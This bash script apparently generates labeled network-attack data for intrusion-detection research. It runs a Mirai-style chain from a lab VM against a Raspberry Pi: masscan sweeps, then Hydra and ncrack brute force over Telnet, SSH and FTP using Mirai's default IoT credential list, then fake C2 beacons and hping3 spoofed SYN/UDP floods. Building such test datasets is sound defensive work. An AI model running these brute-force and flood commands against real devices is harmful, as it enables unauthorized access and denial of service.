#!/bin/bash
# =============================================================
# Mirai-style Attack Chain - 1 Day Run v2 (~18.5 hours)
# VM2 (192.168.1.156) -> RPi (192.168.1.215)
# Target: ~10,000 rows per attack category
# Rates increased from test version for more data
# 5 minute breaks between phases for clean labeling
#
# Phase durations and estimated rows:
#   Phase 1 - Masscan:    1h    (~180 rows)
#   Phase 2 - Telnet BF:  4h    (~8,640 rows)
#   Phase 3 - SSH BF:     5h    (~6,600 rows)
#   Phase 4 - FTP BF:     4h    (~5,760 rows)
#   Phase 5 - C2 Beacon:  4h    (~4,800 rows)
#   Phase 6 - Spoofing:   10min (~3,000 rows)
#   Breaks:   5 x 5min =  25min
#   Total:                ~18h 25min
# =============================================================

TARGET="192.168.1.215"
SUBNET="192.168.1.0/24"
OUTDIR="/root/iot_attacks/mirai_1day"
LOGFILE="$OUTDIR/mirai_1day.log"
TERMLOG="$OUTDIR/terminal.log"
CRED_LIST="$OUTDIR/mirai_creds.txt"
mkdir -p "$OUTDIR"

# Capture all output automatically
exec > >(tee -a "$TERMLOG") 2>&1

# ---- Mirai default credential list ----
cat > "$CRED_LIST" << 'EOF'
root:xc3511
root:vizxv
root:admin
admin:admin
root:888888
root:xmhdipc
root:default
root:juantech
root:123456
root:54321
support:support
root:
admin:password
root:root
root:12345
user:user
admin:
root:pass
admin:admin1234
root:1111
root:666666
root:password
root:1234
root:klv123
Administrator:admin
service:service
supervisor:supervisor
guest:guest
guest:12345
admin:1111
admin:1234
admin:12345
admin:54321
admin:123456
admin:7ujMko0admin
admin:1234567890
admin:pass
admin:meinsm
tech:tech
mother:fucker
EOF

log() {
    echo "[$(date '+%Y-%m-%dT%H:%M:%S')] $1" | tee -a "$LOGFILE"
}

break_phase() {
    log ">>> 5 minute break (clean phase separation) <<<"
    sleep 300
}

log "===== MIRAI CHAIN 1-DAY RUN v2 START ====="
log "Target: $TARGET | Subnet: $SUBNET"
SCRIPT_START=$(date +%s)

# =============================================================
# PHASE 1: Masscan - 1 hour
# Rate: 1000 pps (increased from 500)
# Sweep every 5 minutes = 12 sweeps
# Estimated: ~15 rows/sweep x 12 = ~180 rows
# Note: Masscan generates few flows by design
# =============================================================
log "--- PHASE 1: Masscan subnet sweep (1 hour) ---"
PHASE1_START=$(date +%s)
PHASE1_END=$((PHASE1_START + 3600))

SWEEP=0
while [ $(date +%s) -lt $PHASE1_END ]; do
    SWEEP=$((SWEEP + 1))
    log "Phase 1 sweep #$SWEEP"
    sudo masscan "$SUBNET" \
        -p 21,22,23,80,5000,8080 \
        --rate=1000 \
        --wait=3 \
        -oL "$OUTDIR/masscan_$SWEEP.txt" 2>>"$LOGFILE"
    # Wait until next 5-minute mark
    ELAPSED=$(( $(date +%s) - PHASE1_START ))
    NEXT=$(( SWEEP * 300 ))
    WAIT=$(( NEXT - ELAPSED ))
    if [ $WAIT -gt 0 ] && [ $(date +%s) -lt $PHASE1_END ]; then
        sleep $WAIT
    fi
done

PHASE1_DONE=$(date +%s)
log "Phase 1 done — $SWEEP sweeps in $((PHASE1_DONE - PHASE1_START))s"
break_phase

# =============================================================
# PHASE 2: Hydra Telnet brute force - 4 hours
# Threads: -t 8 (increased from 4)
# Estimated: ~36 rows/min x 240 min = ~8,640 rows
# =============================================================
log "--- PHASE 2: Hydra Telnet brute force (4 hours) ---"
PHASE2_START=$(date +%s)
PHASE2_END=$((PHASE2_START + 14400))

ITER=0
while [ $(date +%s) -lt $PHASE2_END ]; do
    ITER=$((ITER + 1))
    log "Phase 2 iteration #$ITER"
    hydra -C "$CRED_LIST" \
        -t 8 \
        -o "$OUTDIR/hydra_telnet_$ITER.txt" \
        telnet://"$TARGET" 2>>"$LOGFILE"
    sleep 3
done

PHASE2_DONE=$(date +%s)
log "Phase 2 done — $ITER iterations in $((PHASE2_DONE - PHASE2_START))s"
break_phase

# =============================================================
# PHASE 3: ncrack SSH brute force - 5 hours
# Timing: -T 3 (increased from 2)
# Estimated: ~22 rows/min x 300 min = ~6,600 rows
# Note: SSH maxstartups set to 50:30:200 on RPi
# =============================================================
log "--- PHASE 3: ncrack SSH brute force (5 hours) ---"
PHASE3_START=$(date +%s)
PHASE3_END=$((PHASE3_START + 18000))

ITER=0
while [ $(date +%s) -lt $PHASE3_END ]; do
    ITER=$((ITER + 1))
    log "Phase 3 iteration #$ITER"
    sudo ncrack -p 22 \
        --user root \
        -P "$CRED_LIST" \
        -T 3 \
        "$TARGET" >> "$OUTDIR/ncrack_ssh.txt" 2>>"$LOGFILE"
    sleep 3
done

PHASE3_DONE=$(date +%s)
log "Phase 3 done — $ITER iterations in $((PHASE3_DONE - PHASE3_START))s"
break_phase

# =============================================================
# PHASE 4: Hydra FTP brute force - 4 hours
# Threads: -t 16 (increased from 4, FTP handles more)
# Estimated: ~24 rows/min x 240 min = ~5,760 rows
# =============================================================
log "--- PHASE 4: Hydra FTP brute force (4 hours) ---"
PHASE4_START=$(date +%s)
PHASE4_END=$((PHASE4_START + 14400))

ITER=0
while [ $(date +%s) -lt $PHASE4_END ]; do
    ITER=$((ITER + 1))
    log "Phase 4 iteration #$ITER"
    hydra -C "$CRED_LIST" \
        -t 16 \
        -o "$OUTDIR/hydra_ftp_$ITER.txt" \
        ftp://"$TARGET" 2>>"$LOGFILE"
    sleep 3
done

PHASE4_DONE=$(date +%s)
log "Phase 4 done — $ITER iterations in $((PHASE4_DONE - PHASE4_START))s"
break_phase

# =============================================================
# PHASE 5: C2 Beacon simulation - 4 hours
# Beacon every 5 seconds (reduced from 10s) = ~48 beacons/min
# But each beacon = 1 flow = ~48 rows/min
# Estimated: ~48 rows/min x 240 min = ~11,520 rows
# Note: also hits /api/command and /api/config for variety
# =============================================================
log "--- PHASE 5: C2 beacon simulation (4 hours) ---"
PHASE5_START=$(date +%s)
PHASE5_END=$((PHASE5_START + 14400))

BEACON=0
while [ $(date +%s) -lt $PHASE5_END ]; do
    BEACON=$((BEACON + 1))
    TEMP=$(( (RANDOM % 300 + 150) ))
    TEMP_FLOAT="${TEMP:0:-1}.${TEMP: -1}"
    HUM=$(( (RANDOM % 400 + 400) ))
    HUM_FLOAT="${HUM:0:-1}.${HUM: -1}"

    # Primary C2 beacon - sensor data
    curl -s -X POST "http://$TARGET:5000/sensor/json" \
        -H "Content-Type: application/json" \
        -d "{\"device\":\"mirai_bot_vm2\",\"temperature\":$TEMP_FLOAT,\"humidity\":$HUM_FLOAT,\"seq\":$BEACON}" \
        -o /dev/null 2>/dev/null

    # Secondary C2 - config check (every 10 beacons)
    if [ $((BEACON % 10)) -eq 0 ]; then
        curl -s "http://$TARGET:5000/api/config" -o /dev/null 2>/dev/null
    fi

    # Tertiary C2 - status check (every 20 beacons)
    if [ $((BEACON % 20)) -eq 0 ]; then
        curl -s "http://$TARGET:5000/health" -o /dev/null 2>/dev/null
        log "Phase 5 beacon #$BEACON"
    fi

    sleep 5
done

PHASE5_DONE=$(date +%s)
log "Phase 5 done — $BEACON beacons in $((PHASE5_DONE - PHASE5_START))s"
break_phase

# =============================================================
# PHASE 6: IP Spoofing - ~10 minutes
# 3 sub-phases x 1000 packets = ~3,000 rows
# 30s break between sub-phases for cleaner data
# =============================================================
log "--- PHASE 6: IP spoofing (~10 minutes) ---"
PHASE6_START=$(date +%s)

log "Phase 6a: Spoofed SYN flood to port 80"
sudo hping3 --spoof 192.168.1.100 \
    -S \
    -i u1000 \
    -p 80 \
    -c 1000 \
    "$TARGET" > /dev/null 2>>"$LOGFILE"
sleep 30

log "Phase 6b: Spoofed SYN flood to port 5000"
sudo hping3 --spoof 192.168.1.100 \
    -S \
    -i u1000 \
    -p 5000 \
    -c 1000 \
    "$TARGET" > /dev/null 2>>"$LOGFILE"
sleep 30

log "Phase 6c: Spoofed UDP flood to port 80"
sudo hping3 --spoof 192.168.1.100 \
    --udp \
    -i u1000 \
    -p 80 \
    -c 1000 \
    "$TARGET" > /dev/null 2>>"$LOGFILE"

PHASE6_DONE=$(date +%s)
log "Phase 6 done in $((PHASE6_DONE - PHASE6_START))s"

# =============================================================
# SUMMARY
# =============================================================
TOTAL_END=$(date +%s)
TOTAL=$((TOTAL_END - SCRIPT_START))
HOURS=$((TOTAL / 3600))
MINS=$(( (TOTAL % 3600) / 60 ))

log "===== MIRAI CHAIN 1-DAY RUN v2 COMPLETE ====="
log "Total runtime: ${TOTAL}s (~${HOURS}h ${MINS}m)"
log "Results in: $OUTDIR"
log ""
log "Estimated row counts:"
log "  Phase 1 (Masscan):   ~180 rows  → device_156_*.csv"
log "  Phase 2 (Telnet BF): ~8,640 rows → device_156_*.csv"
log "  Phase 3 (SSH BF):    ~6,600 rows → device_156_*.csv"
log "  Phase 4 (FTP BF):    ~5,760 rows → device_156_*.csv"
log "  Phase 5 (C2 beacon): ~11,520 rows → device_156_*.csv"
log "  Phase 6 (Spoofing):  ~3,000 rows → device_100_*.csv"
log ""
log "Run count_phases.py on RPi to verify actual counts."
